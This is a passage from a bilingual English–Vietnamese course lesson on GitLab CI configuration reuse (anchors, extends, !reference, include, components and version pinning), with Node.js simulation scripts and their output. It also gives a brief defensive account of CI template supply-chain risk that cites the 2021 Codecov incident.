console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/inputs');
for (const truyen of [{ lenh: 'npm test' }, { node: '24', lenh: 'npm test' }, { node: '18', lenh: 'npm test' }, {}]) {
  console.log(&#96;&#92;ninputs: &#36;{JSON.stringify(truyen)}&#96;);
  try {
    for (const [ten, job] of Object.entries(dung(truyen))) console.log(&#96;  job &#36;{ten}: image=&#36;{job.image} script=&#36;{job.script.join(' ; ')}&#96;);
  } catch (e) {
    console.log(&#96;  LỖI: &#36;{e.message}&#96;);
  }
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/inputs

inputs: {"lenh":"npm test"}
  job test-node-22: image=node:22 script=npm ci ; npm test

inputs: {"node":"24","lenh":"npm test"}
  job test-node-24: image=node:24 script=npm ci ; npm test

inputs: {"node":"18","lenh":"npm test"}
  LỖI: input "node" = "18" không nằm trong options

inputs: {}
  LỖI: thiếu input bắt buộc "lenh"</div>
<p>(<code>LỖI</code> means error: a value outside <code>options</code>, then a missing mandatory input.) The error appears before any job runs: that is the advantage over environment variables, where a typo shows up only once the job is running. <code>include:local</code> and <code>include:project</code> can pass <code>inputs</code> too if the included file declares <code>spec:inputs</code>.</p>
<p>After <code>@</code> you may write: a commit SHA, a tag, a branch name, or <code>~latest</code> / a partial version such as <code>1</code>, <code>1.2</code> (the last two only for components published to the CI/CD Catalog, GitLab's directory of components). The documentation advises pinning a SHA or release tag and avoiding <code>~latest</code> because it can bring breaking changes.</p>
<p>To publish to the Catalog: enable "CI/CD Catalog project" in the project Settings, have a project description and a README, then create a semantic-version tag (<code>major.minor.patch</code>) for a job using the <code>release</code> keyword. The component project's own <code>.gitlab-ci.yml</code> tests itself with <code>$CI_COMMIT_SHA</code>:</p>
<pre><code class="language-yaml">include:
  - component: $CI_SERVER_FQDN/$CI_PROJECT_PATH/node-test@$CI_COMMIT_SHA
    inputs:
      lenh: npm test

stages: [test, release]

tao-release:
  stage: release
  image: $RELEASE_CLI_IMAGE
  rules:
    - if: $CI_COMMIT_TAG
  script:
    - echo "Tạo release $CI_COMMIT_TAG"
  release:
    tag_name: $CI_COMMIT_TAG
    description: "Component $CI_COMMIT_TAG"</code></pre>
<p>(Not run in this lesson — it needs GitLab. <code>RELEASE_CLI_IMAGE</code> is a variable you set yourself: the <code>glab</code> tool image pinned to a specific version, see the component documentation. This project also needs a sample <code>package.json</code> and <code>package-lock.json</code> so <code>npm ci</code> can run.)</p>

<h3>Avoiding unreadable "magic"</h3>
<p>Over-reuse and the opened file shows nothing. The first tool is GitLab itself: in the pipeline editor the <strong>Full configuration</strong> tab shows the result with includes, extends and anchors merged. The second tool is a question: "where does this key come from?". Save <code>05-soi.mjs</code> ("inspect") and run <code>node 05-soi.mjs test</code>:</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import { doc } from './mo-phong.mjs';

// "inspect": where each key of a job comes from. Usage: node 05-soi.mjs test
const ten = process.argv[2] ?? 'test';
const TEP = ['mau-node.yml', 'build.yml', 'chinh.gitlab-ci.yml']; // in merge order
const lop = TEP.map((t) =&gt; [t, doc(fs.readFileSync(new URL(t, import.meta.url), 'utf8'))]);

const nguon = {};
function soi(job, nhan) {
  // parents first, child after: later writes override
  const cha = lop.flatMap(([, c]) =&gt; [c[job]?.extends ?? []].flat());
  cha.forEach((c) =&gt; soi(c, &#96; (qua extends &#36;{c})&#96;));
  for (const [tep, c] of lop)
    for (const [k, v] of Object.entries(c[job] ?? {})) {
      if (k === 'extends') continue;
      const khoa = v?.constructor === Object ? Object.keys(v).map((x) =&gt; &#96;&#36;{k}.&#36;{x}&#96;) : [k];
      khoa.forEach((x) =&gt; (nguon[x] = tep + nhan));
    }
}
soi(ten, '');
for (const [tep, c] of lop)
  for (const k of Object.keys(c.default ?? {})) nguon[k] ??= &#96;&#36;{tep} (default)&#96;;

console.log('MÔ PHỎNG (không phải GitLab thật) — job:', ten);
for (const [k, v] of Object.entries(nguon)) console.log(&#96;  &#36;{k.padEnd(20)} &lt;- &#36;{v}&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — job: test
  variables.NODE_ENV   &lt;- mau-node.yml (qua extends .node)
  before_script        &lt;- mau-node.yml (qua extends .node)
  stage                &lt;- mau-node.yml
  script               &lt;- mau-node.yml
  rules                &lt;- chinh.gitlab-ci.yml
  variables.TZ         &lt;- chinh.gitlab-ci.yml
  image                &lt;- mau-node.yml (default)
  tags                 &lt;- mau-node.yml (default)</div>
<p>Eight keys, from two files through three routes (written directly, <code>extends</code>, <code>default</code>), for a job that just runs <code>npm test</code>. Conventions that keep it readable for the next person:</p>
<ul>
<li>Name hidden jobs after what they do: <code>.node</code>, <code>.deploy-ssh</code>, not <code>.base2</code>.</li>
<li>One or two levels of <code>extends</code>; past three, flatten.</li>
<li>Write at the top of a template file which jobs it provides and which keys consumers may override.</li>
<li>Go easy on global <code>default</code> and <code>variables</code> in templates: the documentation says an included <code>default</code> applies to <em>all</em> jobs in the pipeline.</li>
<li>Three repeated lines may stay repeated. Copying three lines reads better than chasing two levels of moulds.</li>
</ul>
<div class="callout warn"><p><strong>What if your job has the same name as a template job?</strong> GitLab reports no clash; it merges. You think you added a new <code>deploy</code> job, but you are editing the template's <code>deploy</code> and inheriting its <code>rules</code> and <code>environment</code>. Give jobs a clear prefix (<code>labflow-deploy</code>) when you do not mean to override.</p></div>

<h3>The attacker's view: pulling configuration means pulling code that runs with your secrets</h3>
<p>Jobs that arrive through include run on your runner with your project's CI/CD variables. Whoever can edit the template can write commands that run in the pipeline of every project using it. The GitLab documentation compares it directly: for security, it is like pulling a third-party dependency.</p>
<p>A real case of the same family: in 2021 Codecov announced that its "Bash Uploader" script, which customers downloaded and ran in CI, had been modified to send environment variables, secrets included, elsewhere. Customers had to rotate all CI secrets. It was not <code>include:remote</code>, but the lesson is the same: content fetched at run time from a place you do not control is your supply chain.</p>
<p>Defences: pin a SHA; read the diff before upgrading; protect branches and tags in the template project and require review; limit <code>include:remote</code>, and if you must use it add <code>integrity</code>; never write secrets into template files.</p>

<h3>Three platforms side by side</h3>
<table>
<thead><tr><th>Task</th><th>GitHub Actions</th><th>Jenkins</th><th>GitLab CI</th></tr></thead>
<tbody>
<tr><td>Sharing across repositories</td><td>reusable workflow, action</td><td>shared library (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-1-shared-library">lesson 5.1</a>)</td><td><code>include</code>, component</td></tr>
<tr><td>What it really is</td><td>Calling a job or a step</td><td>Calling Groovy code</td><td>Merging YAML</td></tr>
<tr><td>Parameters</td><td><code>with:</code></td><td>Function arguments</td><td><code>inputs:</code></td></tr>
<tr><td>Pinning</td><td><code>@SHA</code>, <code>@tag</code></td><td><code>@Library('name@v1')</code></td><td><code>ref:</code>, <code>@version</code></td></tr>
</tbody>
</table>

<h3>Step by step 2: on your GitLab.com</h3>
<p>Create one more empty project called <code>ci-templates</code> on GitLab.com. Assume the <code>ci-templates</code> and <code>labflow</code> folders are cloned next to <code>b73</code> inside <code>jgc-lab</code>:</p>
<pre><code class="language-bash">cd ~/jgc-lab/ci-templates
cp ../b73/mau-node.yml .
git add mau-node.yml && git commit -m "mau node 1.0.0"
git tag v1.0.0 && git push origin HEAD v1.0.0

cd ../labflow
git switch -c thu-include
cp ../b73/chinh.gitlab-ci.yml .gitlab-ci.yml
cp ../b73/build.yml build.yml
<span class="tok-comment"># fix nhom-cua-ban and ref, then:</span>
git add .gitlab-ci.yml build.yml && git commit -m "ci: dung template chung"
git push -u origin thu-include</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab or GitLab Runner) — on your machine you should see:</strong> the pipeline of branch <code>thu-include</code> has three jobs <code>test</code>, <code>lint</code>, <code>build</code> although the main file does not spell them all out; the Full configuration tab of the pipeline editor shows that <code>test</code> has only the <code>$CI_COMMIT_BRANCH</code> rule and both <code>NODE_ENV</code> and <code>TZ</code>. If <code>npm test</code> or <code>cp</code> is red, check that your <code>labflow</code> repository really has <code>src/</code>, <code>package.json</code>, <code>package-lock.json</code>. <strong>Done when:</strong> changing <code>ref</code> to a tag that does not exist means no job runs and GitLab reports a configuration error about the include; changing it back turns it green.</p></div>

<h3>cuongthai.com: when you do not need this yet</h3>
<p>cuongthai.com has one VPS, GitHub Actions handles checks (lint, typecheck) and a few side jobs; the web app is deployed by one script run by hand. One repository, one consumer: keeping the configuration in a single file is enough. The <code>deploy-nha.sh</code> script is already "reuse" at its simplest: a sequence written once and called many times.</p>
<p>It is worth extracting once two or three repositories build the same way (say several Node services of a SWP391 group project) and someone owns the template. Without an owner each repository ends up pinned to a different old version.</p>

<h3>How companies do it</h3>
<ul>
<li>A dedicated group or project holds templates/components, changed through reviewed merge requests, released by tag with a changelog.</li>
<li>Application projects pin versions; an upgrade is its own merge request with a readable diff, reverted if it breaks.</li>
<li>The template project has a pipeline that tests itself before releasing.</li>
<li>Interns are often asked to: "add a scan stage to this repository" (usually one <code>include</code> line), "the pipeline went red after the platform team changed the template", "remove copied YAML using <code>extends</code>". The first step is always to open the merged configuration and note the template version in use.</li>
</ul>

<h3>Interviewers will ask</h3>
<p><strong>1 (intern). "How does <code>extends</code> differ from a YAML anchor?"</strong></p>
<ul>
<li><em>Sample answer:</em> anchors are handled by the YAML parser, within one file, one level of merge; <code>extends</code> is handled by GitLab, deep merges and works across included files.</li>
<li><em>Follow-up:</em> "Why can anchors not cross include?" Because each file is parsed as YAML on its own before merging.</li>
<li><em>Common mistake:</em> saying <code>extends</code> appends commands to <code>script</code>. Arrays are replaced.</li>
</ul>
<p><strong>2 (intern/fresher). "A job in the pipeline is not in <code>.gitlab-ci.yml</code>. Where do you look?"</strong></p>
<ul>
<li><em>Sample answer:</em> check <code>include</code>, open Full configuration, then open that project at the pinned <code>ref</code>.</li>
<li><em>Follow-up:</em> "Why the exact ref?" Because the template project's <code>main</code> may differ from what the pipeline uses.</li>
<li><em>Common mistake:</em> searching the runner settings. Runners do not define jobs.</li>
</ul>
<p><strong>3 (1–2 years). "The pipeline went red this morning with no new commit. Why?"</strong></p>
<ul>
<li><em>Sample answer:</em> an include follows a branch or <code>~latest</code>, or a tag was moved; it can also be an unpinned Docker image, runner or dependency.</li>
<li><em>Follow-up:</em> "Why does retrying the job pass while a new pipeline fails?" A retried job uses the old snapshot; a new pipeline fetches includes again.</li>
<li><em>Common mistake:</em> retrying over and over without comparing the two pipelines' configurations.</li>
</ul>
<p><strong>4 (3+ years). "How would you design shared CI for several teams?"</strong></p>
<ul>
<li><em>Sample answer:</em> small components, clear inputs, semantic versions, self-testing pipeline, consumers pin, and a way to announce and retire old versions.</li>
<li><em>Follow-up:</em> "A security fix must reach every project now?" That is the trade-off: strict pinning needs a way to open upgrade merge requests in bulk and track who is still old.</li>
<li><em>Common mistake:</em> one giant template for every project type, driven by dozens of variables.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>node 01-anchor-extends.mjs</code>. In <code>neo.gitlab-ci.yml</code>, change <code>test-neo</code> to use <code>extends: .chung</code> instead of the <code>&lt;&lt;</code> line; predict the <code>variables</code> line before rerunning.</li>
<li>In <code>chinh.gitlab-ci.yml</code>, delete the whole <code>rules</code> key of <code>test</code>, then run <code>node 03-gop.mjs</code>.</li>
<li>Add to <code>chinh.gitlab-ci.yml</code> a <code>build</code> job with the single key <code>script: [echo thay]</code>; run <code>node 05-soi.mjs build</code>. Undo both edits (delete the <code>build</code> job you just added, give <code>test</code> back its <code>rules: - if: $CI_COMMIT_BRANCH</code>) before doing step 5.</li>
<li>In <code>node-test.yml</code>, add <code>"26"</code> to <code>options</code> and add a set <code>{ node: '26', lenh: 'npm test' }</code> to <code>06-component.mjs</code>.</li>
<li>Do "Step by step 2" if you have GitLab.com.</li>
</ol><p><strong>Done when:</strong> step 1 <code>test-neo</code> prints <code>NODE_ENV, TZ, DB_HOST</code>; step 2 <code>test</code> has two rules, the first containing <code>merge_request_event</code>; step 3 the <code>script</code> line points to <code>chinh.gitlab-ci.yml</code> while <code>stage</code> still points to <code>build.yml</code>; step 4 prints job <code>test-node-26</code>.</p></div>
<p>🛠 For your project topic (chapter 7 milestone): write down which part of the pipeline will become a template, what consumers may change, and how it is pinned.</p>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Anchor / alias</span><span class="v">YAML syntax <code>&amp;name</code> and <code>*name</code>, one file only.</span></div>
<div class="kv"><span class="k">Hidden job</span><span class="v">A name starting with a dot; never runs, used as a mould.</span></div>
<div class="kv"><span class="k">extends</span><span class="v">A job deep-merges configuration from a mould; arrays are replaced.</span></div>
<div class="kv"><span class="k">!reference</span><span class="v">A GitLab tag that takes exactly one part of another job's configuration.</span></div>
<div class="kv"><span class="k">include</span><span class="v">Merges other YAML files into the pipeline.</span></div>
<div class="kv"><span class="k">Component</span><span class="v">Versioned configuration with inputs, publishable to the Catalog.</span></div>
<div class="kv"><span class="k">Pinning</span><span class="v">Naming one exact version by SHA or tag.</span></div>
<div class="kv"><span class="k">integrity</span><span class="v">SHA256 hash of a remote file; a mismatch fails the pipeline.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Anchors live in one file and merge one level; <code>extends</code> deep merges and crosses includes.</li>
<li>Arrays are never joined automatically; use <code>!reference</code> to insert.</li>
<li>The main file beats included files, and same-named jobs merge without any error.</li>
<li>Pin a SHA or protected tag; following a branch lets others change your pipeline.</li>
<li>Components give a clear interface through <code>inputs</code>; mistakes fail at pipeline creation.</li>
<li>Before editing, open the merged configuration and answer "where does this key come from".</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/yaml/includes/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">GitLab — Use CI/CD configuration from other files</span><span class="lc-sub">Include merge rules, overrides, file limits.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/yaml_optimization/" target="_blank" rel="noopener">
  <span class="lc-ico">⚓</span>
  <span class="lc-body"><span class="lc-title">GitLab — Optimize CI/CD YAML</span><span class="lc-sub">Anchors, extends, !reference with expanded examples.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/components/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD components</span><span class="lc-sub">Project layout, versions, Catalog publishing, security advice.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/inputs/" target="_blank" rel="noopener">
  <span class="lc-ico">🎛️</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD inputs</span><span class="lc-sub">spec:inputs: types, defaults, options, regex.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">🕵️</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update 2021</span><span class="lc-sub">The official notice about the modified Bash Uploader script.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 7 · Bài 7.3 · tái sử dụng cấu hình CI</span>
<h2>Viết một lần, nhiều project cùng dùng — nhưng phải biết job của mình đến từ đâu và đang chạy phiên bản nào</h2>
<p class="lead">Bài này trả lời: làm sao để mười repo không chép tay cùng một đoạn <code>.gitlab-ci.yml</code>, chọn anchor, <code>extends</code>, <code>!reference</code>, <code>include</code> hay component khi nào, và ghim phiên bản thế nào để sáng thứ Hai pipeline không tự đổi. Học xong bạn đọc được một pipeline "kéo" cấu hình từ nhiều nơi và chỉ ra từng dòng đến từ đâu.</p>

<p>Tình huống tuần đầu thực tập: job <code>test</code> đỏ. Bạn mở <code>.gitlab-ci.yml</code>, tệp chỉ có mười dòng và không có job nào tên <code>test</code>. Job đó nằm ở một repo khác, do đội khác giữ, được kéo vào bằng <code>include</code>. Không biết cơ chế này thì bạn không biết phải mở tệp nào.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-12-1-reusable-workflow">GitHub Actions 12.1 — workflow dùng lại</a>: tách phần chung ra, khai input, ghim phiên bản. Ở GitHub, workflow được gọi là một job tách riêng. GitLab thì <em>trộn văn bản cấu hình</em> vào chung một pipeline rồi mới chạy. Còn <a href="/courses/github-actions/learn?lessonSlug=ga-12-4-mau-cho-to-chuc">12.4</a> đã cho thấy GitHub Actions không nhận khoá gộp <code>&lt;&lt;</code> của YAML; GitLab thì nhận, và đó là chỗ có bẫy.</p></div>

<p>Cần có sẵn: thư mục <code>jgc-lab</code> đã cài <code>js-yaml</code>, project <code>labflow</code> và runner tag <code>jgc-lab</code> từ <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>; Node 22 trở lên; đã học job và <code>default</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">bài 6.2</a>), <code>rules</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">bài 6.4</a>). Tạo thư mục <code>jgc-lab/b73</code>; mọi tệp của bài nằm cạnh nhau trong đó.</p>

<h3>Liên tưởng: sổ tay quy trình chung của công ty</h3>
<p>Mỗi project có một kế hoạch làm việc riêng (<code>.gitlab-ci.yml</code>). Công ty có một sổ tay chung: "test thì làm thế này, build thì làm thế kia".</p>
<ul>
<li><strong>Anchor</strong> (neo YAML): bạn đánh dấu một đoạn rồi ghi "chép lại đoạn trên vào đây". Chỉ có tác dụng trong cùng một tờ giấy.</li>
<li><strong><code>extends</code></strong> (kế thừa): "làm theo mẫu A, riêng mấy mục này đổi như sau".</li>
<li><strong><code>!reference</code></strong> (tham chiếu): "lấy đúng mục số 3 của mẫu A, dán vào giữa danh sách của tôi".</li>
<li><strong><code>include</code></strong> (kéo tệp vào): kẹp thêm vài trang của sổ tay công ty vào kế hoạch của mình.</li>
<li><strong>Component</strong> (khối cấu hình đóng gói): một biểu mẫu có phiên bản, có ô trống bắt buộc phải điền.</li>
</ul>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">đọc từng tệp YAML</span><span class="lz-d">Anchor và alias được giải ngay ở đây, trong phạm vi một tệp.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">gộp include</span><span class="lz-d">Các tệp kéo vào gộp theo thứ tự khai; tệp chính gộp sau cùng.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">giải extends, !reference</span><span class="lz-d">Lúc này mọi tệp đã nằm chung nên trỏ qua tệp được.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">chụp ảnh cấu hình</span><span class="lz-d">GitLab lưu bản đã ghép khi tạo pipeline.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">runner nhận job</span><span class="lz-d">Runner chỉ thấy job đã ghép xong, không biết nó đến từ tệp nào.</span></div>
</div>

<h3>extends vs anchor YAML: nhìn giống nhau, gộp khác nhau</h3>
<p>Lưu thành <code>neo.gitlab-ci.yml</code>. Tên bắt đầu bằng dấu chấm (<code>.chung</code>) là <strong>job ẩn</strong>: không chạy, chỉ làm khuôn.</p>
<pre><code class="language-yaml">.chung: &amp;chung
  image: node:22
  variables:
    NODE_ENV: test
    TZ: Asia/Ho_Chi_Minh
  before_script:
    - npm ci

test-neo:
  &lt;&lt;: *chung
  variables:
    DB_HOST: postgres
  script:
    - npm test

test-extends:
  extends: .chung
  variables:
    DB_HOST: postgres
  script:
    - npm test

lint-thieu:
  extends: .chung
  before_script:
    - node --version
  script:
    - node --check src/server.mjs

lint-du:
  extends: .chung
  before_script:
    - !reference [.chung, before_script]
    - node --version
  script:
    - node --check src/server.mjs</code></pre>
<p>Đọc ba kí hiệu: <code>&amp;chung</code> đặt nhãn cho khối; <code>*chung</code> gọi lại khối đó; <code>&lt;&lt;:</code> nghĩa là "trộn các khoá của khối đó vào map đang viết" (map = tập cặp khoá: giá trị).</p>
<p>Máy soạn không có GitLab, nên bài dùng một bản mô phỏng nhỏ viết bằng Node. Nó dùng <code>js-yaml</code> (thư viện đọc YAML thật) rồi tự áp quy tắc ghép theo tài liệu. Lưu thành <code>mo-phong.mjs</code>:</p>
<pre><code class="language-javascript">// MÔ PHỎNG thu nhỏ cách GitLab ghép cấu hình. Không phải mã của GitLab.
import yaml from 'js-yaml';

class ThamChieu { constructor(duong) { this.duong = duong; } }
const the = new yaml.Type('!reference', { kind: 'sequence', construct: (d) =&gt; new ThamChieu(d) });
const schema = yaml.DEFAULT_SCHEMA.extend([the]);
export const doc = (chu) =&gt; yaml.load(chu, { schema });

const laMap = (v) =&gt; v?.constructor === Object;
// gộp sâu: hai bên đều là map thì gộp tiếp; còn lại (mảng, chuỗi) bên sau THAY bên trước
export function gop(a, b) {
  if (!laMap(a) || !laMap(b)) return b;
  const kq = { ...a };
  for (const [k, v] of Object.entries(b)) kq[k] = k in a ? gop(a[k], v) : v;
  return kq;
}

export function moExtends(cauHinh, ten, sau = 0) {
  if (sau &gt; 11) throw new Error('extends quá 11 tầng');
  const { extends: cha = [], ...rieng } = cauHinh[ten];
  const nen = [cha].flat().reduce((t, c) =&gt; gop(t, moExtends(cauHinh, c, sau + 1)), {});
  return gop(nen, rieng);
}

export function moThamChieu(cauHinh, v) {
  if (v instanceof ThamChieu) return moThamChieu(cauHinh, v.duong.reduce((o, k) =&gt; o[k], cauHinh));
  if (Array.isArray(v)) return v.flatMap((x) =&gt; moThamChieu(cauHinh, x));
  if (laMap(v)) return Object.fromEntries(Object.entries(v).map(([k, x]) =&gt; [k, moThamChieu(cauHinh, x)]));
  return v;
}

const TOAN_CUC = ['include', 'stages', 'default', 'variables', 'workflow'];
// trả về các job chạy thật (bỏ job ẩn), đã mở extends, !reference và default
export function jobCuoi(cauHinh) {
  const ten = Object.keys(cauHinh).filter((t) =&gt; !TOAN_CUC.includes(t) &amp;&amp; !t.startsWith('.'));
  return Object.fromEntries(ten.map((t) =&gt; {
    const job = moThamChieu(cauHinh, moExtends(cauHinh, t));
    for (const [k, v] of Object.entries(cauHinh.default ?? {})) job[k] ??= v;
    return [t, job];
  }));
}

// tệp include gộp theo thứ tự khai; tệp chính gộp SAU CÙNG nên thắng
export function ghepInclude(tepChinh, lay) {
  const { include = [], ...chinh } = tepChinh;
  const nen = include.reduce((t, muc) =&gt; gop(t, ghepInclude(doc(lay(muc)), lay)), {});
  return gop(nen, chinh);
}</code></pre>
<p>Bản mô phỏng bỏ qua rất nhiều thứ của GitLab thật: kiểm tên khoá, <code>rules</code>, biến, quyền truy cập, giới hạn số tệp. Nó chỉ trả lời một câu: "ghép xong thì job còn những gì". Giờ lưu <code>01-anchor-extends.mjs</code> và chạy <code>node 01-anchor-extends.mjs</code>:</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import { doc, jobCuoi } from './mo-phong.mjs';

const cauHinh = doc(fs.readFileSync(new URL('neo.gitlab-ci.yml', import.meta.url), 'utf8'));
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/yaml_optimization');
for (const [ten, job] of Object.entries(jobCuoi(cauHinh))) {
  console.log(&#96;&#92;n&#36;{ten}&#96;);
  console.log('  variables    :', Object.keys(job.variables).join(', '));
  console.log('  before_script:', job.before_script.join(' ; '));
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/yaml_optimization

test-neo
  variables    : DB_HOST
  before_script: npm ci

test-extends
  variables    : NODE_ENV, TZ, DB_HOST
  before_script: npm ci

lint-thieu
  variables    : NODE_ENV, TZ
  before_script: node --version

lint-du
  variables    : NODE_ENV, TZ
  before_script: npm ci ; node --version</div>
<p>Hai job đầu viết gần như giống hệt, kết quả khác hẳn:</p>
<ul>
<li><code>test-neo</code> <strong>mất</strong> <code>NODE_ENV</code> và <code>TZ</code>. Khoá gộp <code>&lt;&lt;</code> chỉ trộn một tầng: bạn khai lại <code>variables</code> thì cả map cũ bị thay.</li>
<li><code>test-extends</code> giữ đủ ba biến. <code>extends</code> <strong>gộp sâu</strong> (deep merge): map lồng trong map cũng được gộp từng khoá.</li>
<li><code>lint-thieu</code> mất <code>npm ci</code>. Mảng (danh sách) như <code>script</code>, <code>before_script</code>, <code>rules</code> <strong>không bao giờ được nối</strong>, chỉ bị thay.</li>
<li><code>lint-du</code> dùng <code>!reference [.chung, before_script]</code> để chèn đúng danh sách của khuôn vào giữa danh sách của mình.</li>
</ul>
<table>
<thead><tr><th>Câu hỏi</th><th>anchor + <code>&lt;&lt;</code></th><th><code>extends</code></th><th><code>!reference</code></th></tr></thead>
<tbody>
<tr><td>Ai hiểu nó</td><td>Bộ đọc YAML</td><td>GitLab</td><td>GitLab (thẻ riêng)</td></tr>
<tr><td>Map lồng nhau</td><td>Thay cả map</td><td>Gộp sâu</td><td>Lấy đúng phần được trỏ</td></tr>
<tr><td>Mảng</td><td>Thay; chèn nguyên khối bằng <code>*ten</code> được</td><td>Thay</td><td>Chèn vào giữa danh sách</td></tr>
<tr><td>Qua tệp include</td><td><strong>Không</strong></td><td>Được</td><td>Được</td></tr>
</tbody>
</table>
<p><code>extends</code> nhận cả danh sách, ví dụ <code>extends: [.node, .co-postgres]</code>: khoá trùng thì khuôn đứng <strong>sau</strong> thắng, và job của bạn thắng tất cả. Muốn bỏ hẳn một khoá thừa kế, gán <code>null</code> (ghi <code>variables: {}</code> thì biến của khuôn vẫn còn). Tài liệu cho phép lồng tới 11 tầng nhưng khuyên đừng quá 3.</p>

<h3>Chạy thử từng bước 1: vì sao anchor không qua được tệp khác</h3>
<p>Lưu <code>02-qua-tep.mjs</code>. Nó viết "tệp mẫu" có anchor, rồi thử dùng từ tệp khác theo hai cách:</p>
<pre><code class="language-javascript">import { doc, ghepInclude, jobCuoi } from './mo-phong.mjs';

const tepMau = '.chung: &amp;chung&#92;n  before_script: [npm ci]&#92;n';
const dungNeo = 'include: [{ local: /mau.yml }]&#92;ntest:&#92;n  &lt;&lt;: *chung&#92;n  script: [npm test]&#92;n';
const dungExtends = 'include: [{ local: /mau.yml }]&#92;ntest:&#92;n  extends: .chung&#92;n  script: [npm test]&#92;n';

try {
  doc(dungNeo);
} catch (e) {
  console.log('js-yaml thật, đọc tệp dùng *chung:', e.reason);
}
console.log('MÔ PHỎNG (không phải GitLab thật) — include rồi extends:');
console.log(jobCuoi(ghepInclude(doc(dungExtends), () =&gt; tepMau)).test);</code></pre>
<div class="out">js-yaml thật, đọc tệp dùng *chung: unidentified alias "chung"
MÔ PHỎNG (không phải GitLab thật) — include rồi extends:
{ before_script: [ 'npm ci' ], script: [ 'npm test' ] }</div>
<p>Lỗi dòng đầu là lỗi thật của <code>js-yaml</code>: alias <code>*chung</code> không có nhãn tương ứng trong tệp này. GitLab sẽ báo bằng câu chữ khác, nhưng lý do giống: tài liệu ghi anchor chỉ có hiệu lực trong tệp định nghĩa nó. Cần dùng qua tệp thì dùng <code>extends</code> hoặc <code>!reference</code>.</p>

<h3>include: một tệp CI dùng chung cho nhiều project</h3>
<p>Công ty tạo một project riêng, ví dụ <code>ci-templates</code>, chứa phần chung. Mỗi project ứng dụng kéo về. Có năm nguồn:</p>
<table>
<thead><tr><th>Kiểu</th><th>Lấy từ đâu</th><th>Ghim bằng gì</th></tr></thead>
<tbody>
<tr><td><code>include:local</code></td><td>Tệp trong cùng repo, cùng nhánh</td><td>Đi theo commit của bạn</td></tr>
<tr><td><code>include:project</code> + <code>file</code></td><td>Project khác trên cùng GitLab</td><td><code>ref</code>: SHA, tag hoặc nhánh</td></tr>
<tr><td><code>include:remote</code></td><td>Một URL công khai</td><td><code>integrity</code> (mã băm nội dung)</td></tr>
<tr><td><code>include:template</code></td><td>Mẫu đi kèm GitLab</td><td>Không có <code>ref</code>; theo bản GitLab đang chạy</td></tr>
<tr><td><code>include:component</code></td><td>Project component</td><td><code>@phiên-bản</code> trong địa chỉ</td></tr>
</tbody>
</table>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">project ci-templates · mau-node.yml</div><div class="lz-nsub">Phần chung, do một người hoặc một đội giữ; phát hành bằng tag v1.0.0.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">project labflow · build.yml</div><div class="lz-nsub">Phần riêng của ứng dụng, kéo bằng include:local.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">project labflow · .gitlab-ci.yml</div><div class="lz-nsub">Kéo 1 và 2, rồi ghi đè vài khoá. Gộp sau cùng.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">pipeline của labflow</div><div class="lz-nsub">Chạy bản đã ghép, bằng runner và biến của labflow.</div></div></div>
</div>
<p>Phần chung của LabFlow, lưu thành <code>mau-node.yml</code> (trên GitLab thật nó nằm ở project <code>ci-templates</code>):</p>
<pre><code class="language-yaml">stages: [test, build]

default:
  image: node:22
  tags: [jgc-lab]

.node:
  variables:
    NODE_ENV: test
  before_script:
    - npm ci

test:
  extends: .node
  stage: test
  script:
    - npm test
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH</code></pre>
<p>Một job build giữ ngay trong repo ứng dụng, lưu thành <code>build.yml</code>:</p>
<pre><code class="language-yaml">build:
  extends: .node
  stage: build
  script:
    - mkdir -p dist
    - cp -r src package.json package-lock.json dist/
  artifacts:
    paths: [dist/]
    expire_in: 1 day</code></pre>
